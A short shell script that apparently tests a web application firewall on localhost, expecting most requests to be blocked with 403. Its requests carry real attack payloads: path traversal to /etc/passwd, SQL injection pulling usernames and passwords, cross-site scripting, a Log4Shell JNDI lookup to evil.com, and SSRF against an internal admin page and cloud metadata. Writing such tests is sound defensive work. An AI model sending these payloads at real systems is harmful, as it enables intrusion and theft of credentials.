#!/bin/sh

echo test1 200
curl -ik -H "User-Agent: Mozilla/5.0" https://localhost:8083
echo test2 403
curl -ki "https://localhost:8083/?file=../../etc/passwd"
echo test3 403
curl -ki "https://localhost:8083/?id=1+UNION+SELECT+username,password+FROM+users"
echo test4 403
curl -ki "https://localhost:8083/?q=<script>alert(1)</script>"
echo test5 403
curl -ki -H "User-Agent: Nikto/2.1.6" https://localhost:8083
echo test6 403
curl -ki -H 'X-Api-Version: ${jndi:ldap://evil.com/a}' https://localhost:8083
echo test7 403
curl -ki "https://localhost:8083/?url=http://127.0.0.1:8080/admin"
echo test8 403
curl -ki "https://localhost:8083/?url=http://169.254.169.254/latest/meta-data/"